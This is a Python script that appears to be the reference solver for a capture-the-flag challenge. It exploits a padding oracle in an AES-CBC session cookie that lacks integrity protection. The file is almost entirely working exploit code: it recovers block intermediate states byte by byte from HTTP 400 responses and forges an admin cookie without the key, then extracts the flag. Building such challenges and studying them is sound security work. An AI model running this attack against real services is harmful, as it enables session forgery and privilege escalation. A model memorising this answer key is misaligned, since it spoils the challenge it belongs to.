"""Reference exploit for crypto-cbc-padding-oracle (contract: PROJECT.md §7.3).

Runs in the solver container: python - --host HOST --port PORT  (script via stdin).

The session cookie is AES-CBC with no integrity check, and /vault returns HTTP 400 only
when PKCS#7 padding is invalid. That padding oracle lets us forge a cookie that decrypts
to `uid=<12 hex>;role=admin` without the key (CBC-R): pick the last ciphertext block at
random, recover its intermediate state one byte at a time, then set the preceding block
so the plaintext is what we want; repeat backwards until the first block becomes the IV.
Opening /vault with that cookie renders the admin page, whose FLAG_MARKER the middleware
swaps for our flag.
"""

import argparse
import base64
import os
import re

import requests

BLOCK = 16
TARGET = b"uid=000000000000;role=admin"  # valid uid + admin role → admin page


def b64(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode()


def valid_padding(session: requests.Session, base: str, raw: bytes) -> bool:
    """True if the cookie decrypts with valid padding (any status other than 400)."""
    resp = session.get(f"{base}/vault", cookies={"vault": b64(raw)}, timeout=10)
    return resp.status_code != 400


def intermediate(session: requests.Session, base: str, block: bytes) -> bytes:
    """Recover D_K(block) byte by byte via the padding oracle."""
    inter = bytearray(BLOCK)
    prev = bytearray(BLOCK)
    for pad_val in range(1, BLOCK + 1):
        idx = BLOCK - pad_val
        for j in range(idx + 1, BLOCK):
            prev[j] = inter[j] ^ pad_val
        for guess in range(256):
            prev[idx] = guess
            if not valid_padding(session, base, bytes(prev) + block):
                continue
            if pad_val == 1:
                # Guard against the natural-padding false positive: perturb the
                # previous byte; real \x01 padding is unaffected.
                prev[idx - 1] ^= 0xFF
                confirmed = valid_padding(session, base, bytes(prev) + block)
                prev[idx - 1] ^= 0xFF
                if not confirmed:
                    continue
            inter[idx] = guess ^ pad_val
            break
        else:
            raise SystemExit(f"oracle found no byte at position {idx}")
    return bytes(inter)


def forge(session: requests.Session, base: str, plaintext: bytes) -> bytes:
    """Build IV || C1 || ... || Cn that decrypts to plaintext with valid PKCS#7 padding."""
    padlen = BLOCK - (len(plaintext) % BLOCK)
    plaintext += bytes([padlen]) * padlen
    blocks = [plaintext[i : i + BLOCK] for i in range(0, len(plaintext), BLOCK)]
    cipher = os.urandom(BLOCK)  # arbitrary final ciphertext block
    out = cipher
    for block in reversed(blocks):
        inter = intermediate(session, base, cipher)
        cipher = bytes(i ^ p for i, p in zip(inter, block))  # preceding block
        out = cipher + out
    return out  # the leading block is the IV


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, required=True)
    args = parser.parse_args()
    base = f"http://{args.host}:{args.port}"

    session = requests.Session()  # keeps the middleware's connection-id cookie
    forged = forge(session, base, TARGET)
    resp = session.get(f"{base}/vault", cookies={"vault": b64(forged)}, timeout=10)
    match = re.search(r"flagloop\{[A-Za-z0-9_]{8,64}\}", resp.text)
    if not match:
        raise SystemExit("flag not found")
    print(match.group(0))


if __name__ == "__main__":
    main()
